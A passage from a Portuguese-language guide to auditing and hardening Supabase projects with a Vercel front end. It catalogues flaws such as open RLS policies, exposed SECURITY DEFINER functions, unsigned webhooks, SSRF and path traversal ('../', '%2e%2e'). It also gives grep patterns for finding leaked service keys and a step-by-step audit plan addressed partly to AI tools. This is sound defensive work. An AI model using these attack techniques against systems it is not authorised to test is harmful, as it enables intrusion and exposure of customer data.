# Guia completo de auditoria de segurança: Supabase + front na Vercel

Este guia junta tudo o que aprendemos auditando e endurecendo um sistema real (painel administrativo,
páginas públicas para clientes, pagamentos, WhatsApp, contratos, arquivos privados). Ele foi escrito para
**três tipos de leitor**:

- **Quem não é técnico:** cada falha começa com "Em palavras simples". Dá para entender o risco e decidir.
- **Quem programa:** cada falha tem "Como achar", "Como corrigir" (com código), "Como confirmar" e "Armadilha".
- **Uma IA (Claude, Cursor, Kiro, ChatGPT…):** o roteiro da Parte 3 é o passo a passo que ela deve seguir.

> Use este material **só em projetos seus ou que você tem autorização para testar.**

## Sumário

1. [Conceitos em 10 minutos (glossário)](#parte-1--conceitos-em-10-minutos)
2. [As 20 regras de ouro](#parte-2--as-20-regras-de-ouro)
3. [Roteiro da auditoria, passo a passo](#parte-3--roteiro-da-auditoria-passo-a-passo)
4. [Catálogo de falhas (o que procurar e como corrigir)](#parte-4--catálogo-de-falhas)
5. [Como corrigir sem quebrar: publicação segura](#parte-5--como-corrigir-sem-quebrar-publicação-segura)
6. [Padrões de desenho aprovados](#parte-6--padrões-de-desenho-aprovados)
7. [Incidentes reais e lições](#parte-7--incidentes-reais-e-lições)
8. [Checklist final](#parte-8--checklist-final)
9. [Vazamento pelo navegador: abas Rede, Console e Aplicação (F12)](#parte-9--vazamento-pelo-navegador-abas-rede-console-e-aplicação-f12)
10. [Método de trabalho: da varredura à prova (rodada de 18/12/2026)](#parte-10--método-de-trabalho-da-varredura-à-prova-rodada-de-18122026)

Arquivos de apoio (mesma pasta): `referencias/consultas.sql`, `referencias/padroes-correcao.sql`,
`referencias/pecas-de-codigo.md`, `referencias/ferramentas.md`, `scripts/`.

---

## Parte 1 — Conceitos em 10 minutos

Se você entender estes termos, entende 90% das falhas deste guia.

| Termo | Em palavras simples |
|---|---|
| **Supabase** | O "servidor pronto": banco de dados Postgres + login + arquivos + funções. O site conversa direto com ele. |
| **Chave pública (anon key)** | A chave que vai dentro do site. **Qualquer pessoa consegue copiar.** Ela não é segredo, e toda a segurança tem que funcionar mesmo com ela nas mãos de um estranho. |
| **Visitante (`anon`)** | Quem usa o site sem login. No banco, é o papel `anon`. |
| **Logado (`authenticated`)** | Quem fez login. **Atenção:** "logado" inclui funcionário bloqueado, funcionário sem permissão e, se o cadastro estiver aberto, qualquer pessoa da internet que criou conta. |
| **Chave de serviço (`service_role`)** | A chave-mestra. Passa por cima de todas as regras. **Nunca** pode ir para o navegador; só o servidor usa. |
| **RLS (Row Level Security)** | As regras de "quem vê qual linha" de cada tabela. Sem RLS, a tabela fica aberta para quem tiver a chave pública. |
| **Policy** | Uma regra da RLS. Ex.: "o cliente só vê os próprios pedidos". Uma policy `USING (true)` significa "todo mundo vê tudo". |
| **GRANT / REVOKE** | A permissão de **usar** a tabela ou a função (antes mesmo da RLS). O Supabase, por padrão, dá permissão demais. |
| **Função do banco (RPC)** | Um "procedimento" que o site chama: `supabase.rpc('nome')`. |
| **`SECURITY DEFINER`** | Função que roda com o poder de quem a criou (o dono do banco), **pulando a RLS**. Útil e perigosa: se o visitante puder chamá-la, ela faz por ele o que a RLS proibiria. |
| **View** | Uma "tabela virtual" feita de uma consulta. Por padrão **ignora a RLS** das tabelas de base. |
| **Edge Function** | Código que roda no servidor do Supabase (Deno). É onde vão as regras que não podem ficar no navegador. |
| **`verify_jwt`** | Configuração da Edge Function. `true` **não** significa "só logado": a chave pública também é um JWT válido e passa. |
| **Bucket** | Uma pasta de arquivos no Storage. Pública = qualquer um com o link abre. |
| **Link assinado (signed URL)** | Link temporário para um arquivo privado. Vence sozinho. |
| **Token** | Um código secreto num link (`?token=...`). Só é seguro se for longo, aleatório, individual, com validade e revogável. |
| **HMAC** | Uma "assinatura" de um texto com uma chave secreta. Serve para provar que um link foi gerado pelo servidor. |
| **CORS** | A lista de sites que podem chamar suas funções pelo navegador. `*` = qualquer site. |
| **XSS** | Quando um texto gravado por alguém vira código que roda no navegador de outra pessoa (e rouba o login dela). |
| **IDOR** | Trocar um id na requisição e ver/alterar o que é de outra pessoa. |
| **Enumeração** | Descobrir se algo existe pela diferença das respostas ("CPF não existe" × "senha errada"). |
| **Limite de tentativas (rate limit)** | Barreira contra quem tenta adivinhar códigos e senhas por força bruta. |
| **Falha fechada** | Quando algo dá errado (segredo faltando, consulta falhou), o sistema **recusa**. O contrário, falha aberta, libera. |
| **Migration** | Arquivo SQL versionado que muda o banco. Tudo que muda o banco deve virar migration no git. |
| **Transação desfeita** | `begin; ...; rollback;`: roda tudo e desfaz no fim. Serve para testar sem gravar nada. |
| **42501** | O código de erro "permissão negada" do Postgres. É a prova de que algo está **protegido** (e não só vazio). |

---

## Parte 2 — As 20 regras de ouro

Cada regra nasceu de um problema real (ver Parte 7).

1. **A chave pública é pública.** Pense sempre: "um estranho com a chave do site consegue fazer isto?".
2. **Teste com o papel errado, não com o seu.** Visitante, funcionário sem permissão, bloqueado. O dono vê tudo e esconde os furos.
3. **`[]` não prova nada.** Uma tabela vazia devolve `[]` mesmo aberta. A prova de proteção é o erro 42501/401/403, ou a policy lida no catálogo.
4. **O banco ao vivo é a verdade.** Dumps, migrations antigas e documentação mentem quando alguém mexeu "por fora".
5. **Toda mudança de banco vira migration no git, no mesmo dia.** Correção feita direto no painel some na próxima cópia do banco.
6. **`REVOKE FROM PUBLIC` não basta no Supabase.** Revogue também de `anon` e `authenticated`, e ajuste os privilégios padrão.
7. **`verify_jwt = true` não é "logado".** A autorização real fica no código da função.
8. **Função com `service_role` ignora a RLS.** Autorize quem chama ANTES de ler qualquer dado.
9. **Nunca confie no corpo da requisição para decidir poder** (`automatico: true`, `role`, `user_id`, preço).
10. **Link compartilhado por várias pessoas não é segredo.** Token na URL vai para histórico, prints, logs. Proteja com escopo individual, validade, revogação e prova de identidade.
11. **UUID não é controle de acesso.** Se o id aparece em alguma outra resposta, ele não protege nada.
12. **Dado autodeclarado não prova identidade.** CPF digitado numa conta, nome, telefone: qualquer um digita o de outra pessoa.
13. **Segredo apagado do código continua no histórico do git.** Troque o segredo.
14. **Segredo sem valor de reserva.** `env('X') || 'padrao'` é uma porta dos fundos. Sem o segredo, a função recusa.
15. **Antes de fechar, procure quem usa.** Restringir uma função usada dentro de uma policy derruba telas inteiras.
16. **Ordem de publicação importa.** Caminho novo → telas → publicar → fechar o antigo. Banco antes das funções que dependem dele.
17. **Base de erros é zero.** Se a Vercel roda `tsc` no build, 1 erro de tipo deixa o site parado (já ficou 11 dias).
18. **Nunca teste envio em massa contra produção.** Um teste já disparou 17 WhatsApps reais.
19. **Nunca `supabase config push` como simulação.** Ele aplica tudo sem perguntar.
20. **Registre o que NÃO foi testado.** "Corrigido" sem "como foi testado" e "o que falta testar" é promessa.

---

## Parte 3 — Roteiro da auditoria, passo a passo

Cada fase diz **o que fazer**, **o comando** e **o que esperar**. Uma IA deve seguir na ordem e parar no fim
de cada fase para resumir.

### 3.0 Preparar

1. **Acesso só de leitura ao banco.** Instale o CLI do Supabase e ligue ao projeto:
   ```bash
   supabase login
   supabase link --project-ref <PROJECT_REF>     # o ref está na URL do painel
   supabase migration list --linked              # local × remoto
   ```
   Para rodar SQL sem Docker: `supabase db query --linked "select 1"`. Se o MCP do Supabase disser
   "You do not have permission", use esse comando.
2. **Saber qual banco o site usa:** `.env` (`VITE_SUPABASE_URL`, `NEXT_PUBLIC_SUPABASE_URL`). Não imprima o `.env`
   inteiro; extraia só a variável: `grep '^VITE_SUPABASE_URL=' .env`.
3. **Histórico de migrations alinhado?** `supabase db push --linked --dry-run`. Se ele quiser reaplicar dezenas
   de migrations antigas, o histórico está desalinhado: **pare** e alinhe com
   `supabase migration repair --linked --status applied <versão>` (uma por uma), sem aplicar nada.
4. **Perguntar ao dono:** o que é público de propósito (páginas sem login, links enviados por WhatsApp/e-mail),
   se há dados reais no banco, se há webhooks de pagamento, quem são os perfis (dono, admin, funcionário…).

### 3.1 Inventário

Monte uma lista (vai virar o mapa da auditoria):
- tabelas e views (`referencias/consultas.sql`, seção 1);
- funções do banco e quem pode executá-las (seção 3);
- buckets (seção 6);
- edge functions: `ls supabase/functions`, e o `verify_jwt` de cada uma em `supabase/config.toml`;
- rotas públicas do front (procure no roteador as rotas sem login, ex.: `/contrato/:token`);
- webhooks (funções chamadas por terceiros: pagamento, WhatsApp);
- crons: `select jobname, schedule, command from cron.job;`
- segredos usados: `grep -rn "Deno.env.get" supabase/functions` e `grep -rn "import.meta.env\|process.env" src`.

### 3.2 Banco (catálogo)

Rode as seções de `referencias/consultas.sql`. O que cada uma revela:

| Consulta | Procura | Achado típico |
|---|---|---|
| Tabelas sem RLS | tabela aberta | tabela nova esquecida |
| Policies abertas para `anon`/`public` | `USING (true)`, `IS NOT NULL` | vazamento de clientes |
| Policies que só olham "tem login" | `auth.role()='authenticated'`, `auth.uid() is not null` | qualquer logado (até bloqueado) faz tudo |
| Grants de tabela por papel | `anon` com `INSERT/UPDATE/DELETE/TRUNCATE` | escrita anônima |
| Funções `SECURITY DEFINER` executáveis por `anon`/`authenticated` | funções sem trava interna | segredo lido, SQL livre, saldo alterado |
| Funções sem `search_path` | `proconfig is null` | sequestro de função |
| Views sem `security_invoker` | view que fura a RLS | relatório financeiro aberto |
| Buckets públicos e policies do storage | `public = true`, `anon` gravando | fotos de cliente abertas |
| Crons com chave escrita | `Bearer eyJ...` no comando | chave de serviço no banco |

Depois rode o scanner oficial: `supabase db advisors --linked --type security` (ou painel → Advisors).

### 3.3 Teste do visitante (empírico)

O catálogo diz o que **deveria** acontecer; este teste prova o que **acontece**. Use `scripts/teste-visitante.mjs`:

```bash
# 1) gerar a lista de alvos (tabelas, views, funções e buckets que o visitante alcança)
supabase db query --linked -f skills/auditoria-seguranca/scripts/alvos-visitante.sql > /tmp/alvos.json
# 2) testar só com a chave pública (lê do .env; nunca imprime valores)
node skills/auditoria-seguranca/scripts/teste-visitante.mjs .env /tmp/alvos.json /tmp/resultado.json
```

O script tenta ler cada tabela/view, chama as funções estáveis sem argumento (o servidor recusa `GET` em
função que altera dado) e tenta listar cada bucket. Ele aponta colunas pessoais (cpf, telefone, email,
nascimento, senha, token…) e padrões de CPF/e-mail/telefone, **sem mostrar os valores**.

**Leitura do resultado:**
- "N linhas visíveis" numa tabela de cliente = **vazamento**.
- Tabela vazia (0) não prova proteção: confira a policy (regra 3).
- Funções "não chamadas" (pedem argumento) precisam de revisão manual (Parte 4, C1).

### 3.4 Teste por perfil (em transação desfeita)

Para cada perfil, simule no banco e **desfaça**:

```sql
begin;
  set local role authenticated;
  select set_config('request.jwt.claims', json_build_object('sub','<uuid-do-usuario-de-teste>','role','authenticated')::text, true);
  -- leitura
  select count(*) from public.clientes;
  -- escrita (deve falhar com 42501 para quem não pode)
  update public.configuracoes set valor = 'x' where chave = 'chave_pix';
rollback;
```

Perfis: **visitante** (`set local role anon`), **funcionário sem a permissão**, **funcionário com a permissão**,
**bloqueado** (`ativo = false`), **dono**, **servidor** (`service_role`). Monte a tabela "quem × ação × antes × depois".

**Não esqueça a escrita cruzada:** chame a função com o **seu** id no parâmetro principal e o id de **outra**
pessoa num parâmetro secundário (ex.: `cancelar_pedido(meu_cliente_id, pedido_de_outro)`). Muitos furos
estão aí, não na leitura.

Para testar pela API como funcionário: crie um usuário de teste pela Admin API, com papel limitado, e apague no fim.

### 3.5 Edge functions

Para cada função, responda: **quem pode chamar e o que acontece se um estranho chamar?**

Teste rápido sem disparar nada: chame sem login e com corpo vazio.
- `401/403` = travada.
- `400 "campo obrigatório"` = **aceitou a chamada**, só faltou o dado (provavelmente aberta).
- Lembre que a chave pública passa o `verify_jwt`.

Procure no código (Parte 4, grupo B):
- não chama `auth.getUser()` nem confere papel/permissão;
- decide pelo corpo (`if (body.automatico)`, `body.user_id`, `body.role`);
- cria o cliente `service_role` antes de autorizar;
- recebe id de outro usuário sem conferir hierarquia (admin apagando o dono);
- segredo com reserva (`|| 'default'`);
- `Access-Control-Allow-Origin: *`;
- IP do **primeiro** item de `x-forwarded-for`;
- limite de tentativas que libera quando o banco falha;
- caminho de arquivo vindo do cliente e assinado com `service_role`;
- webhook sem assinatura, ou assinatura opcional;
- mensagem de erro com `e.message` cru.

Rode `scripts/deno-check-todas.sh`: erro de tipo às vezes esconde bug real.

### 3.6 Páginas públicas e links com token

Para cada rota pública, preencha:

| Pergunta | Bom | Ruim |
|---|---|---|
| Como o token é gerado? | `gen_random_bytes(16+)`, `crypto.getRandomValues` | `Math.random`, sequencial, derivado de CPF |
| Quantos bits? | ≥ 128 | < 64 |
| Um por pessoa ou um para todos? | por pessoa (ou link geral + prova de identidade) | um link para a empresa inteira |
| Vence? | sim (ex.: 2 dias depois do evento) | nunca |
| Dá para revogar? | sim | não |
| Limite de tentativas? | por IP e por identidade, com bloqueio longo | nenhum, ou zera a cada 15 min |
| Respostas iguais para "não existe" e "errado"? | sim | não (permite enumerar) |
| O que a API entrega × o que a tela mostra? | só o que a tela mostra | CPF inteiro, dados de terceiros, ids internos |
| Indexação | `X-Robots-Tag: noindex` | sem |
| Token vaza? | `Referrer-Policy`, sem token em log | log grava a URL inteira |

Confirme ao vivo **só com tokens falsos** (`scripts/conferir-endpoints.mjs`). Abra a página com F12 → Rede e
veja o JSON que chega: é o melhor jeito de ver "o que vai a mais". O passo a passo completo (Rede, Console,
Aplicação, Fontes) e os casos reais estão na **Parte 9**.

### 3.7 Front

```bash
grep -rn "dangerouslySetInnerHTML\|document.write\|innerHTML" src
grep -rnE "(href|src)=\{" src            # valores vindos do banco?
grep -rn "service_role\|SERVICE_ROLE" src .env* 2>/dev/null   # nunca com VITE_/NEXT_PUBLIC_
npm audit --omit=dev                      # o que roda em produção primeiro
```

Confira `vercel.json` (ou equivalente): CSP, HSTS, `X-Frame-Options`, `X-Content-Type-Options`,
`Referrer-Policy`, `Permissions-Policy`. Teste em https://securityheaders.com.

### 3.8 Segredos e histórico do git

`scripts/procurar-segredos.sh` procura chaves no código e no **histórico inteiro**. O que já esteve no git
precisa ser trocado no painel do serviço (Supabase, gateway de pagamento, WhatsApp, e-mail…). Confira também:
`select jobname, command from cron.job where command like '%Bearer%';`

### 3.9 Varredura independente (opcional)

Uma segunda opinião acha o que a primeira deixou passar (no nosso caso, um path traversal sério foi achado
assim antes de ir ao ar). Com Claude Code + plugin Claude Security: `/claude-security:claude-security` →
Scan codebase → escopo `supabase/` → esforço `medium`. Sem Claude: Semgrep, ou outra IA com o prompt de
`prompts/outras-ias.md`. Ver `referencias/ferramentas.md`.

### 3.10 Relatório e plano

Para cada achado: **título**, **severidade** (crítico/alto/médio/baixo), **evidência**, **impacto em
linguagem simples**, **correção proposta**, **risco da correção** (o que pode quebrar), **ordem**. Depois, o
plano em fases, começando pelo que é mais grave e mais fácil:

1. **Fase 0 (horas):** fechar funções perigosas para `anon`/`authenticated`, desligar cadastro aberto, trocar segredos expostos.
2. **Fase 1:** policies abertas, grants de escrita anônima, buckets.
3. **Fase 2:** edge functions sem autorização, webhooks.
4. **Fase 3:** páginas públicas e links.
5. **Fase 4:** permissões finas por funcionário, bloqueio imediato.
6. **Fase 5:** endurecimento (search_path, CSP, dependências, noindex).

---

## Parte 4 — Catálogo de falhas

Formato de cada item: **Em palavras simples** → **Como achar** → **Como corrigir** → **Como confirmar** →
**Armadilha**. O código completo está em `referencias/padroes-correcao.sql` e `referencias/pecas-de-codigo.md`.

### Grupo A — Banco de dados

#### A1. Tabela sem RLS
- **Em palavras simples:** a tabela não tem porteiro; quem tem a chave pública lê e escreve.
- **Como achar:** consultas.sql §1.
- **Como corrigir:** `alter table public.x enable row level security;` + policies explícitas. Tabela usada só pelo
  servidor: RLS ligada **sem** policy (tudo negado para a API; o servidor passa).
- **Como confirmar:** visitante recebe 42501 ou `[]` **com** dado na tabela.
- **Armadilha:** o aviso "RLS enabled no policy" é seguro (significa "fechada"); às vezes revela tabelas de backup esquecidas.

#### A2. Policy aberta (`USING (true)`) para visitante
- **Em palavras simples:** a porta tem porteiro, mas a regra dele é "deixa todo mundo entrar".
- **Como achar:** consultas.sql §2 (policies `anon`/`public` sem nenhuma condição de login, header ou permissão).
- **Como corrigir:** trocar `TO public` por `TO authenticated` + condição real; o que for público de propósito
  vira lista explícita de colunas (A7) ou função que devolve só o necessário.
- **Caso real:** uma policy `anon_select_after_insert ... using (true)` deixava qualquer um ler todos os clientes (CPF, telefone, e-mail).

#### A3. Policy "disfarçada" (`IS NOT NULL`)
- **Em palavras simples:** parece que confere o código do link, mas só confere que *existe* um código, não que é o **seu**.
- **Como achar:** policies com `token IS NOT NULL`, `access_token IS NOT NULL`.
- **Como corrigir:** comparar com o header: `token = nullif(current_setting('request.headers', true)::json ->> 'x-access-token', '')`,
  ou (melhor) tirar o acesso direto e servir por edge function (Parte 6.1).

#### A4. Policy que só olha "tem login"
- **Em palavras simples:** "logado pode tudo", incluindo funcionário bloqueado, sem permissão ou um estranho que criou conta.
- **Como achar:** consultas.sql §2b (`auth.role()='authenticated'`, `auth.uid() is not null`, `true` para authenticated).
- **Como corrigir:** função `is_equipe_ativa()` (logado **e** ativo) para ler; `user_has_permission('<caixa>')` ou
  `pode_gravar_area('<area>')` para gravar. Use `(select fn())` na policy (avalia uma vez, não por linha).
- **Armadilha:** "app de uma empresa só, então tudo aberto para logado é intencional" estava **errado**: anulava as
  permissões por funcionário (que só existiam na tela), deixava funcionário trocar a chave PIX e se promover a dono.

#### A5. Grants de tabela totais para `anon` e `authenticated`
- **Em palavras simples:** o Supabase dá, por padrão, poder de ler, gravar, apagar e até **esvaziar** (`TRUNCATE`)
  toda tabela nova. A RLS vira a única barreira, e `TRUNCATE` nem passa pela RLS.
- **Como achar:** consultas.sql §4 (grants por papel) e §5 (privilégios padrão).
- **Como corrigir (em ondas):** 1) `revoke truncate, references, trigger ... from anon, authenticated` + privilégios
  padrão; 2) `revoke delete ... from anon`; 3) `revoke insert, update ... from anon` com grants mínimos por fluxo
  público (inventário de escrita anônima: fluxo → tabela → colunas); 4) `select` por último (maior risco).
- **Como confirmar:** 42501 `permission denied for table` (mais forte que `[]`).

#### A6. Escrita anônima perigosa
- **Em palavras simples:** um estranho consegue **gravar** coisas que o sistema depois executa.
- **Casos reais:** criar "mensagem agendada" que o robô enviava pelo WhatsApp da empresa (golpe em nome dela);
  trocar o destino de links curtos; criar carteira com saldo; inserir permissão de dono para um usuário novo.
- **Como achar:** policies INSERT/UPDATE/DELETE para `anon`/`public` com `with_check` nulo ou `true` (consultas.sql §2);
  ensaio em transação desfeita como visitante.
- **Como corrigir:** remover; quem grava é a equipe logada (com permissão) ou o servidor (sem policy).
- **Armadilha:** policies com nome "Sistema…"/"Webhook…" abertas para `anon` são peso morto: o servidor usa `service_role` e não precisa delas.

#### A7. Coluna sensível exposta junto com a linha
- **Em palavras simples:** a RLS decide **quais linhas**, não **quais colunas**. Se a linha é pública, todas as colunas vão.
- **Como corrigir:** grant por coluna:
  `revoke select on public.viagens from anon; grant select (id, nome, data, ...) on public.viagens to anon;`
  e no front nunca `select('*')` em tabela pública (lista de colunas num arquivo central).
- **Armadilha:** páginas antigas com `select('*')` quebram com 42501: publique o site **antes** da migration.

#### A8. View que fura a RLS
- **Em palavras simples:** a view roda com o poder do dono e mostra tudo, mesmo que as tabelas tenham regras.
- **Como achar:** consultas.sql §7 (views sem `security_invoker=true`) + teste do visitante.
- **Como corrigir:** `alter view public.v set (security_invoker = true);`. View materializada não aceita: tire o `select` de `anon`/`authenticated`.
- **Armadilha:** com `security_invoker`, telas do admin que dependiam do "furo" podem ficar vazias; confira como equipe.
  Para mostrar "nome e foto de terceiros", view não serve: use função `SECURITY DEFINER` que se autoriza.

#### A9. Função `SECURITY DEFINER` executável por quem não devia
- **Em palavras simples:** uma função com poder de dono que qualquer visitante (ou qualquer logado) pode chamar.
- **Casos reais:** função que devolvia o **segredo interno** do servidor (com ele, baixava-se o banco inteiro);
  função de **SQL livre** (`exec_readonly_query`); desligar gatilhos; agendar cron com texto livre; debitar a
  carteira de qualquer cliente; listar e-mails de todos os usuários.
- **Como achar:** consultas.sql §3 (executáveis por `anon`/`authenticated`) e §3b (sem nenhuma checagem de quem chama no corpo).
- **Como corrigir:**
  ```sql
  revoke all on function public.f(args) from public, anon, authenticated;   -- só servidor
  grant execute on function public.f(args) to service_role;
  ```
  Se a equipe precisa chamar: deixe `authenticated` e **coloque a trava dentro** (padroes-correcao.sql §2):
  `if auth.uid() is not null and not public.user_has_permission('x') then raise exception ... using errcode='42501';`
- **Armadilha 1:** no Supabase, `revoke ... from public` **não basta** (há grant direto para `anon`/`authenticated`).
- **Armadilha 2:** função usada **dentro de policy**: se o papel perder o `execute`, a policy inteira passa a dar erro
  (`permission denied for function`). Uma vitrine pública ficou vazia assim. Limite a policy de equipe a `TO authenticated`.
- **Armadilha 3:** segredo exposto precisa ser **trocado** depois do revoke.

#### A10. Função sem `search_path` fixo
- **Em palavras simples:** a função procura tabelas/funções "no caminho"; um atacante com permissão de criar objetos pode pôr uma armadilha com o mesmo nome.
- **Como corrigir:** `alter function public.f(args) set search_path = public, pg_temp;` (gere em lote pelo catálogo, consultas.sql §8).
- **Armadilha:** funções que usam extensões (`gen_random_bytes` do `pgcrypto`) param de achá-las (erro 42883). Use
  `extensions.gen_random_bytes(...)` ou inclua `extensions` no `search_path`.

#### A11. SQL dinâmico (injeção)
- **Como achar:** `select proname from pg_proc where prosrc ~* 'execute'`.
- **Como corrigir:** `format('... %I ...', nome)` para identificadores e `USING` para valores; nunca concatenar texto do usuário.
- **Nota:** o front que usa a API do Supabase já é parametrizado; o risco mora nas funções PL/pgSQL.

#### A12. Tabela de papéis editável
- **Em palavras simples:** se o funcionário consegue editar a tabela que diz "quem é admin", ele vira admin.
- **Como corrigir:** gravar em tabela de papéis/permissões só `is_admin_or_owner()`; admin não promove a dono nem mexe na linha do dono.
- **Armadilha:** `user_metadata` do Supabase Auth é editável pelo próprio usuário. Papel vai em tabela própria ou em `app_metadata`.

#### A13. Bloqueio que não é imediato
- **Em palavras simples:** você bloqueia o funcionário e ele continua usando até o login vencer.
- **Como corrigir:** toda função/policy que lê o papel confere `ativo`; ao bloquear, apague as sessões
  (`delete from auth.sessions where user_id = ...; delete from auth.refresh_tokens where user_id::uuid = ...`) por
  função só do servidor; o front desloga quem foi bloqueado ao voltar para a aba.
- **Como confirmar:** bloco `DO` que conta policies que leem o papel sem conferir `ativo` e falha se houver alguma.

#### A14. Gatilho de trava contornável
- **Caso real:** a trava de "parcela fixa" deixava passar se a parcela **antiga** estivesse paga. Ataque em 2 passos: marcar paga, depois desmarcar e editar.
- **Lição:** trava por gatilho deve olhar **o que muda** (valor, data, dono), não o estado de pagamento.

#### A15. Tabelas de backup e dados parados em produção
- **Como achar:** tabelas `backup_*`, `*_old`, `*_bkp`.
- **Como corrigir:** guardar cópia fora do banco e apagar por migration (com trava que aborta se houver dado inesperado).

#### A16. Restaurar backup como escalada
- **Em palavras simples:** se "restaurar backup" aceita um arquivo montado pelo usuário, ele restaura a tabela de permissões com ele mesmo como dono.
- **Como corrigir:** a restauração ignora tabelas de permissão/configuração, exceto para o desenvolvedor.

### Grupo B — Edge functions (servidor)

#### B1. Função sem checagem de quem chama
- **Em palavras simples:** um endereço na internet que faz coisas importantes para qualquer um.
- **Casos reais:** estornar pagamento só com o id do pedido; trocar o nome de qualquer usuário; gastar a chave de IA
  (custo); fazer o servidor chamar um endereço informado pelo usuário (SSRF); enviar WhatsApp para qualquer número
  pelo número da empresa; listar passageiros com telefone.
- **Como corrigir:** um arquivo comum de guardas, chamado **antes** de ler o corpo e de criar o cliente `service_role`
  (pecas-de-codigo.md §1): `exigirEquipe`, `exigirEquipeQuePode({permissao})`, `exigirDonoOuAdmin`,
  `exigirSegredoInterno` (cron/gatilho). Sem login → 401; logado sem permissão → 403.
- **Como confirmar:** chamar só com a chave pública → 401.

#### B2. "Interno" decidido pelo corpo
- **Caso real:** `if (body.automatico === true)` pulava a autenticação de uma função de backup: um POST anônimo devolvia
  um link para o banco inteiro.
- **Como corrigir:** caminho interno exige segredo no header (`x-internal-secret`), comparado em tempo constante.
  Melhor ainda: apagar o caminho se nada o usa.

#### B3. Crons disparáveis de fora
- **Como corrigir:** o cron chama a função mandando o segredo (lido do Vault por uma função do banco que só o
  servidor executa), e a função exige o segredo.
- **Ordem:** banco primeiro (o disparador já manda o segredo), funções depois. Ao contrário, os crons param com 401.

#### B4. Permissão sem olhar o alvo (hierarquia)
- **Caso real:** admin apagando o dono e o desenvolvedor; admin bloqueado ainda criando contas.
- **Como corrigir:** regras puras e testáveis por alvo (ninguém mexe no desenvolvedor; dono só por dono; ninguém apaga a si mesmo; todo chamador `ativo`).

#### B5. Link com token usado como chave-mestra
- **Caso real:** o link de um comprovante (enviado ao operador) abria uma busca em **toda** a base de clientes, com telefone e dívida.
- **Regra:** link com token **identifica**, não **autoriza** ação de operador. Ação de operador exige login de equipe com permissão.

#### B6. Função que gera link ou assina arquivo sem checar quem pede
- **Caso real:** a "prévia" de um link de presente devolvia o link assinado para quem tivesse a chave pública e o id.
- **Regra:** toda função que **assina**, **gera link** ou **assina URL de arquivo** checa o chamador.

#### B7. Segredo com valor de reserva
- **Como achar:** `grep -rnE "get\(['\"][A-Z_]+['\"]\)\s*(\|\||\?\?)" supabase/functions`.
- **Casos reais:** `JWT_SECRET || 'your-secret-key-change-in-production'` (forjar sessão de qualquer cliente); token da
  instância de WhatsApp caindo para o número global; chave de um link caindo para a de outro e depois para a `service_role`.
- **Como corrigir:** segredo obrigatório; ausente → recusa (503).

#### B8. Mesmo segredo para finalidades diferentes
- **Caso real:** link de presente e link de comprovante assinados com a mesma chave e o mesmo formato: quem tinha um, tinha assinatura válida no outro.
- **Como corrigir:** chave dedicada por finalidade + rótulo na mensagem (`'comprovante:v1:' + id`) + 128 bits + comparação em tempo constante (pecas-de-codigo.md §2).

#### B9. IP forjável no limite de tentativas
- **Em palavras simples:** o limite "por IP" usava um cabeçalho que o próprio atacante escreve; a cada tentativa ele "trocava de IP".
- **Como corrigir:** `cf-connecting-ip` → `x-real-ip` → **último** item de `x-forwarded-for`. Guarde o IP como HMAC, nunca puro (pecas-de-codigo.md §4).

#### B10. Limite que falha aberto
- **Em palavras simples:** se o banco do contador falha, o limite some.
- **Como corrigir:** em login e prova de identidade, falhe fechado (503). Onde o limite não é a única barreira (formulário de contato), falha aberta pode ser aceita, **por escrito**.

#### B11. CORS `*`
- **Como achar:** `grep -rn "Access-Control-Allow-Origin.*\*" supabase/functions`.
- **Como corrigir:** lista vinda de segredo (`ALLOWED_ORIGINS`, `SITE_URL`) + localhost; origem desconhecida recebe a
  primeira da lista (o navegador bloqueia); `Vary: Origin` (pecas-de-codigo.md §3).
- **Armadilha:** grave os segredos **antes** de publicar as funções. Domínio esquecido = site parado, e o sintoma
  parece falha de rede ("Failed to send a request to the Edge Function").

#### B12. Domínio vindo do corpo
- **Caso real:** o link de verificação no PDF usava o `origin` enviado pelo cliente; dava para gerar documento oficial apontando para um site falso.
- **Como corrigir:** só `SITE_URL` do servidor.

#### B13. Webhook sem assinatura (ou com assinatura opcional)
- **Em palavras simples:** qualquer um finge ser o banco/gateway e avisa "pagamento aprovado".
- **Como corrigir (três barreiras):** 1) assinatura conferida (sem segredo → 503; sem header → recusa; HMAC em tempo
  constante); 2) reconsultar o status na API do provedor (não confiar no corpo); 3) conferir valor, referência e
  idempotência. Ids validados antes de montar URL (`^\d{1,20}$`).
- **Armadilhas:** a) "replay": repetir um aviso antigo para **rebaixar** um pedido pago; regra: nunca mover um pedido
  pago para trás por webhook. b) id cru na URL da API do provedor permitia `../` e `%2e%2e` (o servidor fazia GET em
  qualquer endpoint com o token do comerciante). c) Provedor sem assinatura (alguns de WhatsApp): chave longa por
  instância no endereço do webhook, comparada em tempo constante.

#### B14. Remetente não conferido (mensagens e botões)
- **Caso real:** um toque em botão do WhatsApp com um código de 2 caracteres confirmava pagamentos; o texto do botão é controlado por quem manda a mensagem.
- **Como corrigir:** a ação só vale se vier do número do operador da sessão, na instância certa; qualquer outro remetente recebe **silêncio** (não confirma que a sessão existe).

#### B15. Mensagem de erro com detalhe interno
- **Como corrigir:** resposta genérica (`erro_interno`); detalhe só no log do servidor, sem dado pessoal.

#### B16. Sessão própria que não pode ser revogada
- **Em palavras simples:** um login de 7 dias continua valendo depois de trocar a senha ou desativar a conta.
- **Como corrigir:** versão da sessão no token (`sessao_versao`/`senha_alterada_em`) e checagem de `ativo` em toda função.

### Grupo C — Dados públicos, links e identidade

#### C1. Função pública que entrega conteúdo antes da prova
- **Caso real:** a função do link de contrato entregava o contrato inteiro (com CPF, assinatura, selfie, IP) **antes**
  da pessoa digitar o CPF, e continuava entregando depois do link vencer e do contrato ser assinado.
- **Como corrigir:** a função pública devolve só metadados (nome, número, situação, prazo); o conteúdo sai do servidor
  depois da prova (CPF certo) e só enquanto válido. Teste de regressão: bloco `DO` que lê a definição da função e
  falha se um campo sensível voltar (padroes-correcao.sql §6).

#### C2. Identidade por dado autodeclarado
- **Caso real:** a conta de cliente aceitava qualquer CPF digitado, e a foto privada era entregue "a quem tem aquele CPF".
- **Regra:** dado que o próprio usuário digita nunca prova identidade. Vínculo feito pela equipe, ou prova que só o titular tem.

#### C3. Prova de identidade adivinhável
- **Em palavras simples:** "CPF + 4 últimos dígitos do telefone" são 10.000 combinações; com o bloqueio zerando a cada 15 minutos, dá para tentar todas em dias.
- **Como corrigir:** dois níveis de limite (curto para rajada + longo de 24 h por identidade e por IP); números num arquivo central.
  Conta para registrar: 20 tentativas/24 h por CPF = 200 em 10 dias contra 10.000 combinações.

#### C4. Link único para todos
